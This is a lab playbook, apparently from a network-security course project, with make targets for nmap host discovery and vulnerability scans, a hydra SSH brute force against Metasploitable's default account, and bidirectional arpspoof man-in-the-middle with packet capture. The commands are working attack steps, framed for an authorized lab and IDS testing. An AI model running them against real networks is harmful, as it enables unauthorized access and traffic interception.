# 02 · Attack playbook

Each phase is one `make` target. Targets `home` means: authorized lab only.

## Phase 1 — Host discovery

```bash
make recon            # or: nmap -sn 192.168.56.0/24
```

`01-recon.sh` does:

1. **Discovery** — `nmap -sn 192.168.56.0/24` (ARP-based on the local wire).
2. **Full scan** — `nmap -sS -sV -O -p- --min-rate 1000 -T4` (falls back to
   `-sT` without root). Artifacts land in `logs/nmap-<ts>/`.
3. **Vuln pass** — `--script vuln` on the common services.

Why `-sS`/`-O` need root: raw sockets + fingerprinting. `make recon` uses `sudo`
implicitly for the SYN scan only if you ran it as root; otherwise it degrades
cleanly.

## Phase 2 — SSH brute force

```bash
make brute
```

Under the hood:

```bash
hydra -l msfadmin -P wordlists/pass.txt -t 4 -f -V ssh://192.168.56.101
```

- `-t 4` keeps the rate gentle so Suricata's `type both` threshold fires.
- `-f` stops on the first valid credential.
- Successes/attempts are logged to `logs/hydra-<ts>.log`.

Metasploitable's well-known throwaway account is `msfadmin:msfadmin`. This is a
lab demo — never brute force accounts you do not own.

## Phase 3 — ARP spoofing (MITM)

```bash
sudo sysctl -w net.ipv4.ip_forward=1          # handled by the script
make arpspoof DUR=30 SNIFF=1
```

`03-arpspoof.sh`:

1. Enables `ip_forward` (records the original value).
2. Optional `SNIFF=1` starts a tcpdump on forwarded traffic → `captures/mitm-*.pcap`.
3. Runs **both directions** of `arpspoof` (target→gw and gw→target).
4. On exit (timer/Ctrl-C) it kills the spoofers and **flushes/re-asserts ARP**
   so the victim and gateway recover automatically.
5. Restores `ip_forward`.

Terminal-3 alternative to watch the kill live:

```bash
sudo tcpdump -i eth0 -nn 'host 192.168.56.101'
```

### Why bidirectional poisoning matters

Poisoning only the target means you see target→gw but not the replies. Poisoning
both puts you squarely in the path so the capture shows both halves of every
conversation.

## Phase 4 — Confirm you are in the middle

```bash
arp -n 192.168.56.101     # should now show YOUR mac, not the target's
```

## Order matters

```
preflight → capture start → recon → brute → arpspoof → capture stop → analyze
```

`make capture ACT=start` before the attacks guarantees the SSH handshakes and ARP
frames are on disk for the Wireshark deliverable.
